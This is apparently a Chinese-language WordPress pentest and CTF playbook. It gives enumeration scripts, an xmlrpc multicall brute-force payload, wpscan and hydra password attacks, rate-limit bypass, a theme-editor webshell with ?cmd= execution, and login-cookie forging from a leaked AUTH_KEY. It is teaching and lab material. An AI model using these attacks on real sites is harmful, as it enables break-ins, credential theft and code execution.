---
title: WordPress 渗透与 CTF 利用
categories: ["web"]
topics: ["指纹枚举", "插件漏洞面", "xmlrpc 放大", "REST API 与 nonce", "上传与编辑器"]
signals: ["wp-content", "wp-json", "xmlrpc.php", "wp-login.php", "readme.html", "wp-config"]
load_when: 目标出现 wp-content/wp-json/wp-login.php 等 WordPress 特征，需要枚举版本、插件或找上传/爆破/配置泄露入口时使用。
---

# WordPress 渗透与 CTF 利用

> **适用版本**：WordPress 4.x – 6.x（2003 至今的各分支差异在文中标注），插件/主题按各自版本
> **最后更新**：2026-12-05
> **覆盖**：指纹与版本枚举、插件/主题漏洞面定位、xmlrpc.php 放大与爆破、用户枚举、REST API 与 nonce、上传与编辑器、数据库前缀与 wp-config 泄露
> **参考**：WordPress 官方文档、WPScan 文档、WordPress REST API Handbook、各类 CVE 公告与厂商公告

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**第一信号**：响应体里出现 `/wp-content/`、`/wp-includes/`、`wp-emoji-release.min.js`、`?ver=6.x` 形式的静态资源版本号；响应头 `X-Powered-By: PHP/x.y`；`/wp-json/` 返回 JSON 命名空间；`/wp-login.php` 返回登录页；`/feed/` 返回 RSS 且 `<generator>` 标签带版本。

**5 分钟命令清单**：

```bash
# 1. 基础指纹（首页与常见静态资源）
curl -sS -D - http://TARGET/ -o /tmp/idx.html | head -40
grep -oE 'wp-(content|includes)/[^"]+' /tmp/idx.html | sort -u | head -20
grep -oE '\?ver=[0-9.]+' /tmp/idx.html | sort -u | head -20

# 2. 版本枚举的四个免费口子
curl -sS http://TARGET/readme.html | grep -iE 'Version|wp_version' | head
curl -sS http://TARGET/feed/ | grep -oE '<generator>[^<]+' | head
curl -sS http://TARGET/wp-json/ | python3 -m json.tool 2>/dev/null | head -40
curl -sS 'http://TARGET/wp-links-opml.php' | grep -i generator

# 3. 关键路径探活（状态码 + 长度）
for p in wp-login.php wp-admin/ xmlrpc.php wp-config.php wp-config.php.bak \
         .htaccess readme.html license.txt wp-cron.php wp-json/wp/v2/users; do
  code=$(curl -s -o /dev/null -w '%{http_code}:%{size_download}' "http://TARGET/$p")
  echo "$code  $p"
done

# 4. REST 用户枚举 + 站点信息
curl -sS 'http://TARGET/wp-json/wp/v2/users?per_page=100'
curl -sS 'http://TARGET/?rest_route=/wp/v2/users'

# 5. xmlrpc 放大探活（注意：这一步会真的做认证尝试，CTF 里确认后可放量）
curl -sS -X POST http://TARGET/xmlrpc.php \
  -H 'Content-Type: text/xml' \
  --data-binary '<?xml version="1.0"?><methodCall><methodName>system.listMethods</methodName><params></params></methodCall>' | head -40
```

| 现象 | 推断 |
| --- | --- |
| `/wp-json/` 直接返回 JSON 且 `namespaces` 含 `wp/v2` | 现代 WP（4.7+），REST 开启，优先试用户枚举与 `context=edit` |
| `/wp-json/` 返回 404 但 `/?rest_route=/` 正常 | 伪静态未开启或 REST 被重写规则屏蔽，改走 `rest_route` 参数 |
| `/readme.html` 有 `Version 6.x` | WordPress 核心版本可知，但通常不是漏洞点，真正漏洞在插件 |
| `/?author=1` 302 到 `/author/admin/` | 用户枚举可用，拿到登录名后进 xmlrpc 爆破或撞库 |
| `/xmlrpc.php` 返回 405 或直接 200 | 405 仍可能被 WAF/规则拦；200 且返回 XML 说明可打放大与爆破 |
| `/wp-config.php` 返回 200 且内容为 PHP 源码 | 极少数配置错误；多为 `wp-config.php.bak`、`.swp`、`~` 备份泄露 |
| 响应头带 `X-Powered-By: Express` 却有 wp-content 目录 | 反向代理下的老站或静态化站点，重点查静态备份与上传目录 |
| `/wp-content/uploads/` 目录可列 | 上传目录未禁索引，直接找 webshell 与备份 |
| `?ver=` 版本与 readme 版本不一致 | 主题/插件静态资源版本，说明主题可能老旧，优先查主题函数 |

## 核心知识点

### 指纹与版本枚举

WordPress 版本来源按可靠性排序：`/feed/` 的 `<generator>WordPress 6.4.2</generator>`（最稳定）> `readme.html` 的 `Version x.y` > 静态资源 `?ver=` > `/wp-json/` 的 `generator` 字段 > 登录页 `wp-admin/css/login.min.css?ver=`。插件版本看 `/wp-content/plugins/<slug>/readme.txt` 的 `Stable tag:`，主题看 `/wp-content/themes/<slug>/style.css` 头部的 `Version:`。

枚举插件最省事的两个来源：首页 HTML 里所有 `/wp-content/plugins/<slug>/` 引用；以及 `/wp-json/` 返回的 `namespaces` 里插件自己注册的命名空间（如 `contact-form-7/v1`、`woocommerce/v3`）。两者合并后逐个取 `readme.txt` 拿版本，再去比对已知漏洞。

```bash
# 从首页+feed+rest 三处汇总插件 slug
{ curl -sS http://TARGET/ ; curl -sS http://TARGET/feed/ ; } \
  | grep -oE 'wp-content/plugins/[a-z0-9._-]+' | cut -d/ -f3 | sort -u
```

### 插件/主题漏洞面

高频可利用点集中在五类：任意文件上传（多数表单/导入类插件）、任意文件读取/下载（备份、导出、日志插件）、SQL 注入（筛选参数、`orderby`/`order` 未白名单）、本地/远程文件包含（模板加载、`include` 拼接）、以及认证绕过（直接调用 `admin-ajax.php` 的 `nopriv` 动作）。主题侧高频是 `functions.php` 里的 `add_action('wp_ajax_nopriv_...')` 未做校验，以及 `timthumb.php` 类图片裁剪脚本的 SSRF/LFI。

排查顺序：先看首页引用了哪些插件 → 是否有 `admin-ajax.php` 的 `action=` 参数在页面 JS 中出现 → 有则列出所有 action 名，逐个试 `nopriv` 调用（不带 cookie）。CTF 里常见的是给出一个插件目录，让你读 `readme.txt` 对比版本，再打已知 PoC。

### xmlrpc.php 放大与爆破

`xmlrpc.php` 支持 `system.multicall`，一次 HTTP 请求可携带数百个 `wp.getUsersBlogs` 调用，把「一次请求一次密码尝试」变成「一次请求 N 次尝试」，绕过基于请求数的限速。同时它对错误响应区分度较高：`incorrect password` 与 `Invalid username` 不同，可同时枚举用户名。

```xml
<?xml version="1.0"?>
<methodCall>
  <methodName>system.multicall</methodName>
  <params><param><value><array><data>
    <value><struct>
      <member><name>methodName</name><value><string>wp.getUsersBlogs</string></value></member>
      <member><name>params</name><value><array><data>
        <value><array><data>
          <value><string>admin</string></value>
          <value><string>P@ssw0rd</string></value>
        </data></array></value>
      </data></array></value></member>
    </struct></value>
  </data></array></value></param></params>
</methodCall>
```

注意现代 WP（5.7+）对 `system.multicall` 在认证场景有额外限制，且 `wp.getUsersBlogs` 会走 `wp_authenticate`，失败次数仍会记入 `wp_login_failures`。CTF 里若目标装了限速插件，multicall 的收益会打折，此时改走 `wp-login.php` 的 cookie 复用或 REST 的 `application_password` 路径。

### 用户枚举

四条独立路径：`/?author=N` 的 302 跳转（`/author/<login>/`，5.x 后在部分主题下失效但登录名仍可从 `Location` 读）；`/wp-json/wp/v2/users` 直接列出 `id/slug/name`；`xmlrpc.php` 的 `wp.getAuthors`；以及登录/找回密码页的差异响应（错误信息不同、`user_login` 不存在时返回文案不同）。REST 路径最稳，被禁用时退回 `?rest_route=/wp/v2/users`，再不行试 `wp-json/wp/v2/users?search=admin`。

### REST API 与 nonce

`/wp-json/wp/v2/posts?context=edit` 在未认证时返回 401，但部分插件自注册的路由忘了 `permission_callback`，会导致 `context=edit` 或 `_fields=...` 直接吐出草稿、私密文章、甚至 `post_password`。nonce 的作用域是「动作 + 用户 + 会话」：`wp_rest` nonce 会打印在前端页面的 `wpApiSettings.nonce` 或 `_wpnonce` 里，拿到未认证页面的 nonce 后可用于 `wp/v2` 的写操作（前提是该路由对订阅者开放）。CSRF 场景里，`admin-ajax.php?action=...&_wpnonce=...` 是标准落点。

### 上传与编辑器

上传入口按可控性排序：主题编辑器（`theme-editor.php`，需 `edit_themes` 权限，直接写 PHP 到主题文件）> 插件编辑器（`plugin-editor.php`，需 `edit_plugins`）> 媒体库（`async-upload.php`，默认按 MIME 与扩展名双重校验，`unfiltered_upload` 权限可绕过）> 插件自带上传（校验最弱）。拿到管理员后最稳的 getshell 顺序是：主题编辑器改 `404.php` 加一句话 → 访问一个不存在的路径触发 → 或用 `wp_update_plugin` 直接写入。CTF 里若只给了低权限账号，优先找 `unfiltered_html` 与 `upload_files` 能力的差异，以及 `wp_check_filetype_and_ext` 对 `.phtml`/`.php5` 的处理。

### 数据库前缀与 wp-config 泄露

默认前缀 `wp_`，但很多站改成随机串，SQL 注入时需要先猜表名：`information_schema.tables where table_name like '%users'` 或直接 `select table_name from information_schema.tables where table_schema=database() and table_name like '%\_%'`。`wp-config.php` 泄露的常见来源是备份文件（`wp-config.php.bak`、`.old`、`.save`、`~`、`.swp`、`.txt`）与编辑器残留（`.wp-config.php.swp`），以及 `wp-content/debug.log` 里的 `DB_` 常量、`AUTH_KEY` 泄露——拿到 `AUTH_KEY`/`SECURE_AUTH_KEY` 可伪造登录 cookie（`wordpress_logged_in_<hash>`），这是绕开密码的经典路径。

```bash
# 备份与残留探活
for s in .bak .old .save .swp ~ .txt .orig .copy .1; do
  curl -s -o /dev/null -w "%{http_code} %{size_download}  wp-config.php$s\n" "http://TARGET/wp-config.php$s"
done
curl -sS http://TARGET/wp-content/debug.log | head -50
```

## 攻击链与解题流程

### Step 1 指纹与版本固化
**目的**：确认是 WordPress，锁定核心版本、主题与已暴露插件，决定后续走核心漏洞还是插件漏洞。
**命令**：`curl -sS http://TARGET/feed/ | grep -oE '<generator>[^<]+'`；`curl -sS http://TARGET/ | grep -oE 'wp-content/(plugins|themes)/[a-z0-9._-]+' | sort -u`；`curl -sS http://TARGET/wp-json/ | python3 -m json.tool | head -40`。
**前提**：能访问首页，站点未做全站 WAF 静态化。
**失败分支**：首页是纯静态或 SPA，则退到 `/wp-login.php`、`/wp-admin/`、`/xmlrpc.php` 三处探活；若三处都 404，说明 WP 装在子目录，试 `/blog/`、`/wp/`、`/wordpress/` 前缀，或者从 `robots.txt` 的 `Disallow:` 拿真实路径。

### Step 2 用户枚举
**目的**：拿到至少一个有效登录名，为爆破/撞库/权限路径做准备。
**命令**：`curl -sS 'http://TARGET/wp-json/wp/v2/users?per_page=100'`；`curl -sI 'http://TARGET/?author=1' | grep -i location`；`curl -sS -X POST http://TARGET/xmlrpc.php -H 'Content-Type: text/xml' --data-binary '<?xml version="1.0"?><methodCall><methodName>wp.getAuthors</methodName><params><param><value><int>0</int></value></param><param><value><string>u</string></value></param><param><value><string>p</string></value></param></params></methodCall>'`。
**前提**：REST 或 author 归档未被禁用。
**失败分支**：REST 返回 `rest_cannot_access` 或空数组，`?author=` 全部 301 到首页，则改用登录页的差异响应枚举：POST `log=<name>&pwd=x` 看 `Unknown username` 与 `incorrect password` 的文案差；再不行直接跳到 Step 3 用常见用户名小字典盲打。

### Step 3 凭据获取
**目的**：拿到可登录账号（管理员最优，订阅者也可用于后续提权与 nonce 利用）。
**命令**：`wpscan --url http://TARGET --usernames users.txt --passwords rockyou.txt --max-threads 20 --password-attack xmlrpc`；或 `hydra -L users.txt -P rockyou.txt TARGET http-post-form '/wp-login.php:log=^USER^&pwd=^PASS^:F=incorrect'`。
**前提**：已拿到用户名；目标未启用强限速或可被 multicall 放大。
**失败分支**：全站 429/封 IP，则降速到 `--max-threads 1 --throttle 3000`，或改打 `wp-login.php` 的 `rememberme` 分支；若目标只暴露低权限账号，转 Step 4 找权限提升面。

### Step 4 认证后利用
**目的**：从低权限或管理员账号落到代码执行或数据库读写。
**命令**：管理员 → `curl -sS -b cookie.txt 'http://TARGET/wp-admin/theme-editor.php?file=404.php&theme=<theme>'` 读表单 nonce，再 POST 写一句话；低权限 → 找 `admin-ajax.php` 的 `nopriv` 动作、查 `wp-json` 里带 `permission_callback => '__return_true'` 的写路由。
**前提**：拿到会话 cookie；主题/插件目录可写（容器化部署常见不可写）。
**失败分支**：目录只读 → 改走数据库落点（`wp_options` 的 `template`/`active_plugins` 注入）或上传媒体后配 `.htaccess`；`DISALLOW_FILE_EDIT` 为 true 时主题编辑器直接不可用，改查 `wp-config.php` 是否可写以注入 `auto_prepend_file`。

### Step 5 落地验证与提权
**目的**：确认 RCE 可用并稳定，拿到 flag 或内网立足点。
**命令**：`curl -sS 'http://TARGET/wp-content/themes/<theme>/404.php?cmd=id'`；随后 `cmd=cat /flag*`、`cmd=env`。
**前提**：写入成功且路径可访问。
**失败分支**：文件写入但访问 403 → 检查 `uploads` 的 `.htaccess` 与 `open_basedir`，改用 `php://filter` 读源码找真实落点；若执行被 `disable_functions` 拦，改用文件读取拿 `wp-config.php` 再横向到数据库。

## 常见变体与绕过

- **REST 被禁用**：`?rest_route=/wp/v2/users` 仍可能可用；再不行用 `admin-ajax.php?action=rest-nonce` 拿 nonce 走 `wp-json` 的别名。
- **xmlrpc 被禁**：`system.multicall` 与 `wp.getUsersBlogs` 常被单独过滤，但 `pingback.ping`（SSRF）、`metaWeblog.newPost`、`wp.uploadFile` 可能仍开。pingback 可用于内网探测与 DNS 外带。
- **登录限速**：`Limit Login Attempts` 类插件按 IP 计数，可用 `X-Forwarded-For` 轮换（若 `REMOTE_ADDR` 取自代理头）或改走 xmlrpc；也可利用 `wp-login.php?action=lostpassword` 触发邮件枚举。
- **上传扩展名过滤**：`.phtml`、`.php5`、`.php7`、`.pht`、`.phar` 视 `AddType` 配置可能被解析；双扩展 `shell.php.jpg` 依赖 `mod_mime` 的 `MultiViews`/`AddHandler` 顺序，成功率低于直接找插件上传。
- **wp-config 前缀混淆**：注入时先 `select database()` 再按 `table_name like '%users'` 模糊匹配，不要硬编码 `wp_users`。
- **AUTH_KEY 泄露伪造 cookie**：拿到 `AUTH_KEY`/`SECURE_AUTH_KEY` 后按 `wordpress_logged_in_<md5(siteurl)>` 构造 `username|expiry|token|hmac`，其中 hmac 是 `hash_hmac('sha256', "username|expiry|token", AUTH_KEY)`——注意不同版本拼接细节有差异，先抓一个真实 cookie 反推。
- **反向代理下的真实 IP**：`X-Real-IP`/`X-Forwarded-For` 若被信任，可绕过基于 IP 的封禁与限速。

## 工具与脚本模板

### 依赖与版本

| 工具 | 用途 | 版本/备注 |
| --- | --- | --- |
| WPScan | 指纹、插件枚举、密码爆破 | 需 Ruby，`--password-attack xmlrpc` 走放大 |
| nuclei | 批量打 WP 相关模板 | `-tags wordpress` |
| curl + jq | 手工探活与 REST 交互 | jq 处理 `/wp-json` 输出 |
| wpprobe / cmseek | 轻量指纹 | 适合无 Ruby 环境 |
| sqlmap | 注入点利用 | `--dbms=mysql --technique=BEU`，注意 `--tamper` |

### 模板 1：一次性枚举脚本

```bash
#!/usr/bin/env bash
# wp_enum.sh TARGET  —— 输出：核心版本、插件、主题、用户
T=${1:?usage: wp_enum.sh http://target}
echo "[*] version"
curl -sS "$T/feed/" | grep -oE '<generator>[^<]+' | head -1
curl -sS "$T/readme.html" | grep -oiE 'Version [0-9.]+' | head -1
echo "[*] plugins"
{ curl -sS "$T/"; curl -sS "$T/feed/"; curl -sS "$T/wp-json/"; } \
  | grep -oE 'wp-content/(plugins|themes)/[a-z0-9._-]+' | sort -u
echo "[*] users"
curl -sS "$T/wp-json/wp/v2/users?per_page=100" | jq -r '.[]? | "\(.id) \(.slug) \(.name)"' 2>/dev/null
for i in 1 2 3 4 5; do
  loc=$(curl -sI "$T/?author=$i" | awk -F': ' 'tolower($1)=="location"{print $2}' | tr -d '\r')
  [ -n "$loc" ] && echo "author=$i -> $loc"
done
```

### 模板 2：REST 侧写操作（拿到 nonce 后）

```bash
# 从任意页面取 wp_rest nonce，然后用它创建草稿（需该路由对当前身份开放）
NONCE=$(curl -sS "$T/" | grep -oE '"nonce":"[a-f0-9]+"' | head -1 | cut -d'"' -f4)
curl -sS -X POST "$T/wp-json/wp/v2/posts" \
  -H "X-WP-Nonce: $NONCE" -H 'Content-Type: application/json' \
  -d '{"title":"poc","content":"poc","status":"draft"}' | jq '{id,status,link}'
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把 `?ver=` 当核心版本 | 枚举出的版本与 `/feed/` 不一致，打错 CVE | 以 `<generator>` 为准，`?ver=` 只作参考 |
| 认为 `/wp-json/wp/v2/users` 一定可用 | 返回 `rest_cannot_access` 就放弃 | 加 `?rest_route=/wp/v2/users` 再试；仍失败则走 `?author=` |
| xmlrpc multicall 当成无限放大 | 请求 200 但 `faultCode` 全是 405 | 先 `system.listMethods` 看是否真的开放 multicall，再决定批量大小 |
| 用管理员 cookie 直接打 theme-editor | 表单返回 `nonce` 校验失败 | 先 GET 页面拿 `_wpnonce`，再带同一 cookie POST |
| 上传 `.php` 后访问 403 | 以为上传失败 | 查 `wp-content/uploads/.htaccess` 内容与 `Options -ExecCGI`；改试 `.phtml` |
| 硬编码 `wp_users` 注入 | sqlmap 报 `table doesn't exist` | 先 `select table_name from information_schema.tables where table_schema=database()` |
| `wp-config.php.bak` 返回 200 但是空 | 以为是假阳性 | 看 `size_download`，并与首页 200 的长度对比 |
| 伪造 cookie 时 hmac 顺序错 | cookie 被判定无效并跳登录 | 抓一条真实 `wordpress_logged_in_*` cookie 反推拼接顺序 |

## 进阶方向

- **插件源码审计**：从 `readme.txt` 的 `Stable tag` 定位版本，diff 相邻版本找未过滤的 `$_GET`/`$_POST` 直通点，重点是 `admin-ajax.php` 的 `nopriv` 动作与 `wp_ajax_` 钩子。
- **对象注入与 PHAR**：WP 生态大量使用 `unserialize`（`wp_options` 的 `_transient_*`、`update_option` 反序列化），配合可控的文件操作（`unlink`/`file_exists`）触发 PHAR 反序列化。
- **REST 权限模型深挖**：`permission_callback` 缺失、`WP_REST_Server::ALLMETHODS`、`args` 的 `validate_callback` 绕过，以及 `_fields`/`_embed` 触发的越权读。
- **多站点（Multisite）**：`wp_blogs`/`wp_site` 表结构、子站管理员跨站提权、`switch_to_blog` 的越权。
- **供应链**：主题/插件更新包的 `wp_update_plugins` 与 `Automatic_Updater` 在可控代理下的中间人面。
- **容器化部署**：`wp-content` 只读、`DISALLOW_FILE_EDIT`、`FS_METHOD=ssh2` 对 getshell 路径的影响与替代落点。

## 参考来源

1. WordPress Codex: Hardening WordPress — https://developer.wordpress.org/advanced-administration/security/hardening/（访问于 2026-12-05）
2. WordPress REST API Handbook — https://developer.wordpress.org/rest-api/（访问于 2026-12-05）
3. WPScan Documentation — https://github.com/wpscanteam/wpscan/wiki/WPScan-User-Documentation（访问于 2026-12-05）
4. WordPress: XML-RPC — https://developer.wordpress.org/reference/classes/wp_xmlrpc_server/（访问于 2026-12-05）
5. WordPress Codex: Editing wp-config.php — https://developer.wordpress.org/advanced-administration/wordpress/wp-config/（访问于 2026-12-05）
6. WordPress Codex: Roles and Capabilities — https://developer.wordpress.org/plugins/users/roles-and-capabilities/（访问于 2026-12-05）
7. WPScan Vulnerability Database — https://wpscan.com/wordpress-security-database（访问于 2026-12-05）
8. WordPress Trac (安全相关工单与修复记录) — https://core.trac.wordpress.org/（访问于 2026-12-05）
9. OWASP WSTG: Testing for XML Injection / Auth — https://owasp.org/www-project-web-security-testing-guide/（访问于 2026-12-05）
